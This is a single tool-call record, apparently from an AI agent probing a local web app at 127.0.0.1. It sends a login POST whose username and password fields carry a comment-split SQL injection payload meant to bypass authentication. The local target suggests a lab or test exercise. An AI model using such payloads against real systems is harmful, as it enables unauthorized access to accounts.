# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 测试注释符变体与密码字段注入","directly_call_identifier":"test_sqli_comment_variants","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin'/*\u0026password=*/OR/*\u0026submit=Login","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32843/admin.php"},"next_movements":[{"id":"auth_sqli_bypass","op":"doing"},{"id":"auth_enum_check","op":"doing"}]}
```

